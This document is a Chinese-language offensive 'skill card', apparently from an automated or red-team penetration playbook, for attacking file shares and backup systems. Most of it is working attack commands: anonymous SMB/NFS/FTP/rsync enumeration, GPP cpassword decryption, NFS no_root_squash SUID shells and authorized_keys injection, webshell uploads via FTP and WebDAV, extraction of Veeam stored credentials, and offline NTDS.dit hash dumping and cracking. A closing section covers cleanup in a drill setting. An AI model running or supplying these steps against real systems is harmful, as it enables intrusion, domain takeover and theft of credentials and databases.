---
name: backup-and-fileserver
aliases: ["445能免密列共享吗", "备份目录里有没有数据库全量", "群晖DSM暴露了怎么进", "rsync模块能不能直接拉", "NFS导出能不能挂载"]
description: >-
  文件共享与备份系统暴露时用（互联网侧或内网可达）。触发：445/139（SMB）、2049+111（NFS）、21（FTP）、873（rsync）、
  5000/5001（群晖 DSM）、80/443 上的 WebDAV；`showmount -e` 有导出、`ftp` 匿名可登、`smbclient -L` 免密列出共享；
  服务器名/共享名/路径出现 backup、bak、veeam、dump、rsync 模块名。
  产出：可读/可写共享清单 + 备份落点里的数据库全量与 NTDS.dit（四档：share-listed / share-writable / backup-acquired / false-positive）。
group: nonweb
chain_stage: ③ 边界突破·数据面
absorbed:
  - file-share-unauth（SMB / NFS / FTP / rsync / WebDAV 五协议共享面）
  - backup-appliance-attack（Veeam / Commvault / Veritas / 国产备份一体机）
  - gpp-decrypt（SYSVOL cpassword）+ ntds-offline（NTDS.dit 离线解析）
version: 1.0.0
---

# 文件共享与备份系统（SMB / NFS / FTP / rsync / WebDAV + 备份一体机）

## 一、触发信号
- 端口命中：`445/139`（SMB/SMB1）、`2049` + `111`（NFS + rpcbind）、`21`（FTP）、`873`（rsync daemon）、`5000/5001`（群晖 DSM / WebDAV）、`80/443` 上的 WebDAV（`PROPFIND` 回 `207`）。
- 备份系统管理面：Veeam `9419`（VBR REST）、`9401/10002`（Enterprise Manager / 传输代理）、Commvault `443/8400`（WebServer / CommServe）、Veritas NetBackup `1556`（PBX）、`13724`（vnetd）、`13782`（bpsdb）、爱数 AnyBackup `9001/8443`、鼎甲 `8443`。
- 命令级判据：`showmount -e <TARGET>` 有导出（不是 `clnt_create: RPC: Program not registered`）；`smbclient -L //<TARGET> -N` 列出共享（不是 `NT_STATUS_ACCESS_DENIED`）；`ftp <TARGET>` 用 `anonymous` 拿到 `230`；`rsync rsync://<TARGET>/` 列出模块。
- 命名信号（命中即优先）：主机名/共享名/路径含 `backup`、`bak`、`veeam`、`dump`、`archive`、`db-backup`、`nightly`、`rsync`、`NAS`、`DSM`、`TS-`（QNAP）。这类命中优先于任何通用 Web 漏洞——备份目录里躺着的是全域凭据。
- 目录级信号：匿名读到的目录里出现 `*.bak` / `*.dmp` / `*.mdf` / `*.gz` / `*.tar*` / `*.zip` / `*.sql` / `*.vbk` / `*.bkf` / `NTDS.dit`。

## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `backup-acquired` | 从备份落点取到**真内容**并解出东西：`NTDS.dit`+`SYSTEM`、数据库全量（`.bak`/`.sql`/`.dmp`）、备份系统恢复点文件 | 文件落地 + `file`/`strings` 认出格式 + `secretsdump` 出 hash 或灌库出一张真实表 |
| `share-writable` | 共享可写且登记落点：SMB 实测建文件成功；NFS `no_root_squash` 且能改宿主文件；WebDAV `PUT` 回 `201/204` | 必须**新建再删除**验证，不接受扫描器的 `WRITE` 标签 |
| `share-listed` | 只能列举/读普通目录，无备份物、无写权限；**或只能列不能读**（列出共享名、打开被拒） | 最低档；能列不能读也记这档，`evidence` 里必须写明"只列不读" |
| `false-positive` | 共享名来自 SMB1 广播/NetBIOS 假回包、`showmount` 命中的是别人家的 RPC、FTP `210` 但 chroot 空目录、备份文件 0 字节或纯加密容器 | 打不开 / 打开是空 / 内容是占位即判假 |

硬门槛：`backup-acquired` 必须落到"能离线读出账号或表"的程度——只看到 `NTDS.dit` 这个文件名不算。`share-writable` 以新建文件成功为准，`smbmap` 的 `READ,WRITE` 在 NTFS ACL 下经常误报。备份文件是加壳容器（`.vbk`/`.bkf`/一体机包）且无配套元数据时按 `false-positive` 处置，转去找备份软件自己的配置库。

## 三、命令

### A. 文件共享未授权 / 弱口令

#### 3.1 SMB：先列、再判读写、再挑备份目录
```bash
smbclient -L //<TARGET> -N -I <TARGET>                        # 匿名列共享；ACCESS_DENIED = 匿名关
smbclient -L //<TARGET> -N -p 139                             # 老 NAS 常只在 139 上给共享表
smbmap -H <TARGET> -u '' -p '' -r --depth 3                   # 递归 3 层，找 backup/bak/dump
nxc smb <TARGET> -u '' -p '' --shares                         # 匿名会话 + 读写标签 + 签名状态
nxc smb <TARGET> -u guest -p '' --shares                      # 匿名关但 guest 常开
nxc smb <TARGET> -u <USER> -p '<PASS>' --shares
nxc smb <TARGET> --gen-relay-list relay.txt                   # 签名未强制 → 交给 ntlm-relay-coercion
# 实测可写（新建再删，别信标签）
smbclient //<TARGET>/<SHARE> -N -c 'mkdir .probe; put /etc/hostname .probe/h; ls .probe; deltree .probe'
# 无凭据挂载只读全量抓（rw 挂业务盘会改 mtime，别干）
mkdir -p /mnt/smb && mount -t cifs //<TARGET>/<SHARE> /mnt/smb -o guest,ro,vers=3.0,iocharset=utf8
# SYSVOL 里的 cpassword（GPP）。匿名/guest 可读 SYSVOL 时这条几乎必中
smbclient //<TARGET>/SYSVOL -N -c 'recurse ON; prompt OFF; mget *'
grep -ril 'cpassword' . | xargs -r grep -o 'cpassword="[^"]*"' | cut -d'"' -f2 | sort -u > cp.txt
while read -r c; do gpp-decrypt "$c"; done < cp.txt           # → 明文口令（域内常直接可登）
```

#### 3.2 NFS：挂载比爆破有用，`no_root_squash` 直接换 shell
```bash
showmount -e <TARGET>                                         # 有导出才继续；空 = 无导出或 rpcbind 被挡
nmap -Pn -p111,2049 --script nfs-showmount,nfs-ls,nfs-statfs <TARGET>
mkdir -p /mnt/nfs && mount -t nfs -o vers=3,nolock <TARGET>:/<EXPORT> /mnt/nfs
ls -la /mnt/nfs; cat /mnt/nfs/etc/exports 2>/dev/null         # 见 no_root_squash 才谈写
# no_root_squash → 造 SUID bash，去目标机执行（需一个执行点：WebShell / 命令注入 / SSH）
cp /bin/bash /mnt/nfs/.b && chmod 4755 /mnt/nfs/.b
# 目标侧执行 /<EXPORT>/.b -p -c id   → euid=0
# 反向利用：直接覆盖 root 的 authorized_keys（不需要执行点）
mkdir -p /mnt/nfs/root/.ssh && printf '%s\n' '<PUBKEY>' >> /mnt/nfs/root/.ssh/authorized_keys
chmod 600 /mnt/nfs/root/.ssh/authorized_keys
# NFSv4 只导出子目录：路径必须写全 <TARGET>:/export/data；写 /data 会 mount: no such file
```

#### 3.3 FTP / SFTP：匿名 + 弱口令 + 递归抓
```bash
curl -s --max-time 8 ftp://<TARGET>/ --user anonymous:anonymous | head    # 匿名可读
nxc ftp <TARGET> -u '' -p '' ; nxc ftp <TARGET> -u anonymous -p anonymous
hydra -L users.txt -P pass50.txt -f -t 4 ftp://<TARGET>       # 小字典即止，FTP 易被审计
lftp -u <USER>,'<PASS>' <TARGET> -e 'set ftp:ssl-allow no; mirror -c --parallel=4 / ./ftp-dump; bye'
lftp -u <USER>,'<PASS>' <TARGET> -e 'set ftp:passive-mode off; ls'        # 被动被墙时用主动
wget -m -nH --cut-dirs=1 --user=<USER> --password='<PASS>' ftp://<TARGET>/ -P ftp-dump 2>/dev/null
find ftp-dump \( -path '*/.ssh/*' -o -name 'id_rsa*' -o -name 'authorized_keys' -o -name '*.bak' \) | head -20
# 可写且落在 web 根：直接落马（执行判据交给 upload-getshell）
curl -T shell.php --user <USER>:'<PASS>' ftp://<TARGET>/wwwroot/shell.php
```

#### 3.4 rsync：`--list-only` 过了就整目录同步（拿全量最快的协议）
```bash
rsync rsync://<TARGET>/                                       # 列模块；空/超时 = 未开或要白名单
rsync --list-only rsync://<TARGET>/<MODULE>/ | head -50
rsync -av --no-motd rsync://<TARGET>/<MODULE>/ ./rsync-dump/   # 匿名全量
rsync -av <USER>@<TARGET>::<MODULE>/ ./rsync-dump/             # SSH 上的 rsync（密钥或 <PASS>）
# 高价值模块整取；模块名带 etc/db/backup 的先取
for m in etc db backup data home; do rsync -av --no-motd rsync://<TARGET>/$m/ ./rsync-$m/ 2>/dev/null; done
grep -rEi 'password|passwd|secret|api[_-]?key|token' rsync-etc/ 2>/dev/null | head -20
find rsync-* \( -name '*.tar*' -o -name '*.sql' -o -name 'ibdata*' -o -path '*/.ssh/*' \) | head -30
```

#### 3.5 WebDAV：能 PUT 就是执行面
```bash
curl -sk -o /dev/null -w '%{http_code}\n' -X OPTIONS https://<TARGET>/     # 看 Allow 里有没有 PUT/MOVE
curl -sk -X PROPFIND -H 'Depth: 1' https://<TARGET>/ | head -30            # 207 且列了文件 = 活着
davtest -url https://<TARGET>/ -auth <USER>:<PASS>                         # 判 PUT/MOVE/可执行后缀
cadaver https://<TARGET>/ <<'EOF'
ls
put /tmp/x.aspx x.aspx
EOF
# 匿名可写 → 落执行文件（按指纹选 aspx / php）
curl -sk -T /tmp/shell.aspx https://<TARGET>/shell.aspx -w '%{http_code}\n'    # 201/204 = 落地
curl -sk -X MOVE https://<TARGET>/x.txt -H 'Destination: https://<TARGET>/x.aspx'
curl -sk "https://<TARGET>/shell.aspx?cmd=id" | head -3
```

### B. 备份系统（高价值，常握全域凭据）

#### 3.6 Veeam：一条链从 REST 到备份文件
```bash
curl -sk -o /dev/null -w '%{http_code}\n' 'https://<TARGET>:9419/api/v1/sessionMngr/?v=latest'
curl -sk https://<TARGET>:9419/api/v1/serverInfo | head -c 400               # 版本/许可，未授权常漏
curl -sk -X POST https://<TARGET>:9419/api/v1/sessions/login -H 'x-api-version: 1.1-rev1' \
  -H 'Content-Type: application/json' -d '{"username":"VeeamBackup\\<USER>","password":"<PASS>"}'   # VeeamBackup = 默认本地账号
# 会话到手：任务清单 + 恢复点清单（知道备份了什么就等于知道该取什么）
curl -sk -H "Authorization: Bearer <TOKEN>" "https://<TARGET>:9419/api/v1/jobs?limit=200" | jq -r '.data[].name'
curl -sk -H "Authorization: Bearer <TOKEN>" "https://<TARGET>:9419/api/v1/backups?limit=200" | jq -r '.data[]|"\(.name)\t\(.platformName)"'
curl -sk -H "Authorization: Bearer <TOKEN>" "https://<TARGET>:9419/api/v1/restorePoints?limit=50" | jq -r '.data[]|.name'
# 恢复点 REST 不给下载时：在已控的 Veeam 主机上从配置库解托管凭据（CVE-2023-27532 类面）
sqlcmd -S localhost -E -Q "SELECT [user_name],[password] FROM [VeeamBackup].[dbo].[Credentials]" -W
grep -aEo '(user(name)?|pass(word)?)[=: ]+[^ ;"]{3,40}' /var/lib/veeam/*.xml 2>/dev/null | head -20
# 备份文件本体：*.vbk/*.vbm 在 Repository 路径里，拷走后本地 Extract 或用 Veeam. Extract.exe
```

#### 3.7 Commvault / Veritas NetBackup / 国产一体机：认端口、认账号、取任务与恢复点
```bash
# Commvault：WebServer 443/8443，CommServe 8400；登录后 clients/jobs 全在控制台 API
curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' https://<TARGET>/webconsole/
curl -sk "https://<TARGET>/commandcenter/api/v4/clients?limit=50" -H "Authtoken: <TOKEN>" | head -c 400
# Veritas NetBackup：1556 PBX / 13724 vnetd / 13782 bpsdb / 443 Web 管理台
curl -sk -o /dev/null -w '%{http_code}\n' https://<TARGET>/netbackup/
nmap -Pn -p1556,13724,13782,443 --script=banner <TARGET>
bpgetconfig -M <MASTER> ; ls -l /usr/openv/netbackup/db/class 2>/dev/null     # 已拿 shell 时：策略与客户端清单
# 国产一体机：爱数 AnyBackup（9001/8443）、鼎甲（8443）、数腾/英方（同 Web 面）
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://<TARGET>:8443/
curl -sk "https://<TARGET>:8443/api/v1/license" | head -c 300                 # 未授权常漏版本与许可
# 登录后固定三件事：① 任务清单（备份了哪些库/文件）② 恢复点（能否直接下载）③ 托管凭据（备份用的高权账号）
```

#### 3.8 备份落点判定：备份里一定有数据库全量 + 配置文件 + 域控 NTDS
```bash
# 按大小排 + 魔数双判，别只看后缀
find /mnt/smb /mnt/nfs ./rsync-dump -type f \( -iname '*.bak' -o -iname '*.dmp' -o -iname '*.gz' -o -iname '*.tar*' -o -iname '*.zip' -o -iname '*.vbk' -o -iname '*.bkf' -o -iname '*.mdf' \) \
  -size +10M -printf '%s\t%p\n' 2>/dev/null | sort -rn | head -30
find /mnt/smb /mnt/nfs ./rsync-dump -type f -size +10M -exec file {} \; | grep -Ei 'SQL Server|MySQL|PostgreSQL|gzip|tar|Zip|MS Windows registry|Active Directory'
# NTDS 三件套必须同源配套：NTDS.dit + SYSTEM（+ SECURITY）；只有 dit 是废的
find /mnt/* -iname 'ntds.dit' -o -iname 'SYSTEM' -o -iname 'SECURITY' | xargs -r ls -l
find /mnt/* -ipath '*sysvol*' -name '*.xml' | head            # 域备份里另有 GPO 与 cpassword
```

#### 3.9 取到之后：离线解析，别在目标上跑
```bash
secretsdump.py -ntds NTDS.dit -system SYSTEM -security SECURITY LOCAL -outputfile ntds-hashes
hashcat -m 1000 ntds-hashes.ntds /usr/share/wordlists/rockyou.txt --username -O -w 4 --force   # NTLM
# MSSQL .bak 灌本机实例；MySQL dump 直接导
sqlcmd -S 127.0.0.1 -E -Q "RESTORE DATABASE loot FROM DISK='/tmp/full.bak' WITH MOVE 'x' TO '/tmp/x.mdf', REPLACE"
mysql -uroot -p'<PASS>' < full.sql && mysql -uroot -p'<PASS>' -e 'select user,authentication_string from mysql.user'
# 实例跑不起来时纯文本捞（备份里口令常是明文或弱 hash）
strings -a full.bak | grep -Ei 'password|passwd|pwd=|uid=|sa;' | sort -u | head -30
```

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| SMB 签名未强制 + 能收到 NetNTLM | 中继/强制认证拿机器账号 | `ntlm-relay-coercion` |
| 共享可写且落在 Web 根 / 启动目录 / 计划任务目录 | 落马或改计划任务 | `upload-getshell`、`windows-persistence` |
| NFS `no_root_squash` + 有执行点 | 造 SUID / 覆盖 `authorized_keys` 提权 | `lpe/linux-lpe`（挂载与写入在本卡 §3.2） |
| 一批可登录凭据（SMB/FTP/rsync/备份账号） | 逐台试打 445/22/3389/5985 | `postexp/lateral-movement` |
| `NTDS.dit` + `SYSTEM` 出 hash | 域内枚举与 DCSync | `postexp/ad-domain-dominance` |
| 数据库全量（用户表 / hash / 手机号） | 计数据成果 + 拼装校验 | `postexp/data-join-assembly`、`postexp/data-quality-verify` |
| 备份系统管理面（Veeam/Commvault/NetBackup） | 恢复点直取 + 托管凭据 + 用它自己的凭据打全域 | 本卡 §3.6/§3.7 + `lateral-movement` |

## 五、常见假阴性（这几条最容易判成"共享没洞"）
1. **匿名禁但 guest 可读**：`nxc smb -u '' -p ''` 回 `STATUS_ACCESS_DENIED` 就收工，漏了 `-u guest -p ''` 与 `-u a -p ''`——SMB 对"任意用户名 + 空口令"常直接给 guest 令牌。
2. **NFS v4 只导出子目录**：`showmount -e` 列 `/export/data`，mount 写 `/data` 必然 `no such file or directory`；而且 v4 可以没有 rpcbind，只测 `showmount` 会判"没导出"。
3. **rsync 只能列不能下载**：`--list-only` 通、`-av` 全 0 字节，是模块 `read only` + `auth users` 半开；改逐文件 `rsync -av rsync://<TARGET>/<MODULE>/<FILE>` 常能拿到。
4. **备份文件加密**：`.vbk`/`.bkf`/一体机包是加壳容器，`file` 只报 `data`；改找同目录 `*.xml` 配置、`*.log`、`.vbm` 元数据与备份软件的凭据库，从"备份软件自己的配置"绕进去。
5. **只打 445 漏 139**：SMB1 会话表在 139 上，`smbclient -p 139` / `nxc smb --port 139` 才能拿到老 NAS 的共享清单。
6. **FTP 被动模式被墙**：登录进到 `230` 但 `LIST` 卡死，是 PASV 端口段没放通；`set ftp:passive-mode off` 用主动模式再试。
7. **WebDAV 只测 GET**：`PROPFIND` 回 405 不代表不支持；先看 `OPTIONS` 的 `Allow`，再在 `/`、`/uploads`、`/dav`、`/remote.php/dav` 四个路径各测一次（Windows / 群晖 / Nextcloud 路径不同）。

## 六、清理与留痕
- 卸载顺序：先 `umount /mnt/smb /mnt/nfs` 再删目录，反序会把挂载点删成空目录、业务盘看起来"丢失"。只读挂载一律 `ro,nolock`，不进业务盘 `rw`。
- 删探针（逐条删 + `ls -l` 复验）：SMB 的 `.probe/`、NFS 的 `.b`（4755 SUID bash）、WebDAV 上传的 `x.aspx`/`shell.php`、`authorized_keys` 里追加的那一行、`ftp-dump` 落地目录。
- 认证痕迹：`/var/log/vsftpd.log`、`/var/log/samba/log.*`、`rsyncd.log`、备份系统 Web 控制台登录审计都会留源 IP；取数时逐步记 URL，事后按时间戳对齐说明。
- 数据不落地：备份文件与 `NTDS.dit` 只下到演练机私有目录（`chmod 700`），解析完压缩加密，不进任何仓库、不外发。
- 留痕四件套写 `runs/backup-<target>.md`：协议 + 目标 + 命中的共享/模块 + 文件清单（大小 + sha256）+ 解析出的账号条数（脱敏）。

## 七、与相邻卡的分工
本卡只做"数据面一条线"：列共享 → 判读写 → 取备份 → 离线解析，一步到位不换卡。主机 shell 已在手、要翻 `config.php` / `.env` / `lsass` / `SAM` 的，交 `postexp/host-credential-harvest`；本卡产出的凭据或 hash 要打下一台（445/22/3389/5985、PtH、票据），交 `postexp/lateral-movement`；§3.2 的 NFS 写入只负责把文件放上去，跨到 `uid=0` 的判据与还原命令在 `lpe/linux-lpe`；备份一体机也是"管理面设备"，其默认口令矩阵与设备侧配置取证在 `nonweb/network-security-device`，本卡只碰它存的东西。
